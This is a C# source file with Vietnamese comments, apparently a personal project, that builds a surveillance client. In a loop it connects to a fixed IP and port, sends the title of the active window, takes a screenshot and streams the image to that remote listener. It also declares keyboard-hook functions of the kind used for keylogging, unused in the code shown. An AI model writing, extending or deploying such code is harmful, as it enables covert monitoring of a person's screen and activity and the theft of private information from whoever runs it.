using System;
using System.Runtime.InteropServices; // Thư viện để mượn đồ Windows
using System.Text;
using System.Net;
using System.Net.Sockets;
// Thư viện để mượn hàm chụp ảnh
using ClientProject;
using System.Data.SqlTypes; // Phải có cái này mới dùng được hàm chụp ảnh


class Program
{
    [System.Runtime.InteropServices.DllImport("user32.dll")]
private static extern bool SetProcessDPIAware();
    
    // 1. Mượn Windows cái hàm lấy "ID" (Handle) của cửa sổ đang dùng
    [DllImport("user32.dll")]
    static extern IntPtr GetForegroundWindow();

    // 2. Mượn Windows cái hàm lấy "Tên" từ cái ID đó
   [DllImport("user32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    static extern int GetWindowText(IntPtr hWnd, StringBuilder text, int count);
    [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
    public static extern IntPtr SetWindowsHookEx(int idHook, LowLevelKeyboardProc lpfn, IntPtr hMod, uint dwThreadId);  
    // Đây chính là cái "định nghĩa" mà máy tính đang tìm kiếm
    public delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);
    [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
    [return: MarshalAs(UnmanagedType.Bool)]
    public static extern bool UnhookWindowsHookEx(IntPtr hhk);
    [DllImport("kernel32.dll", CharSet = CharSet.Auto, SetLastError = true)]
    public static extern IntPtr GetModuleHandle(string lpModuleName);
      static void Main()
    {
        SetProcessDPIAware();
        while(true){
        Socket client = new Socket(AddressFamily.InterNetwork, SocketType.Stream, ProtocolType.Tcp);
        client.Connect("172.20.10.7", 9999);
        Console.WriteLine("3 giay nua tao se lay ten cua so may dang mo...");
        System.Threading.Thread.Sleep(3000); // Cho mày 3 giây để bấm sang tab khác
        
        // BƯỚC A: Lấy cái ID (Handle) - Trả về IntPtr (Cái túi co giãn 4-8 byte)
        IntPtr handle = GetForegroundWindow();

        // BƯỚC B: Tạo một cái "thùng" trống để chứa tên cửa sổ
        StringBuilder name = new StringBuilder(256);

        // BƯỚC C: Đưa cái ID cho Windows và bảo: "Lấy tên bỏ vào thùng này cho tao"
        GetWindowText(handle, name, 256);
        string windowName = Encoding.UTF8.GetString(Encoding.UTF8.GetBytes(name.ToString()));

        
        client.Send(Encoding.UTF8.GetBytes(name.ToString()));
        // 1. Chụp ảnh lấy mảng byte
        byte[] anh = MayAnh.ChupManHinh();
         


        // 2. Lấy độ dài thật sự của mảng (Số dương chắc chắn)
        int doDaiAnh = anh.Length; 
        
       
        // 3. Biến con số độ dài đó thành 4 byte để gửi đi làm "biển báo"
        byte[] sizeBytes = BitConverter.GetBytes(doDaiAnh);
        client.Send(sizeBytes); // Gửi cái biển báo trước
        // --- ĐOẠN GỬI ẢNH CHUYÊN NGHIỆP ---
    int daGui = 0; // Bắt đầu từ 0 byte
    int tongSize = anh.Length;

    while (daGui < tongSize)
    {
        // Tính xem còn bao nhiêu byte nữa thì xong
        int conLai = tongSize - daGui;
        
        // Mỗi lần chỉ gửi một mẩu 8192 byte (8KB) cho mạng nó đỡ nghẽn
        int guiLanNay = (conLai > 8192) ? 8192 : conLai;

        // Lệnh Send này dùng 4 tham số:
        // 1. Mảng byte ảnh
        // 2. Vị trí bắt đầu cắt (daGui)
        // 3. Số lượng byte cần cắt (guiLanNay)
        // 4. Cờ Socket (None)
        int n = client.Send(anh, daGui, guiLanNay, SocketFlags.None);
        
        // Gửi được bao nhiêu thì cộng vào để lần sau "cắt" tiếp từ vị trí đó
        daGui += n; 

        // In ra cho mày nhìn thấy nó chạy
       
    }
   
    System.Threading.Thread.Sleep(3000);
        }
        

        

       
    }
}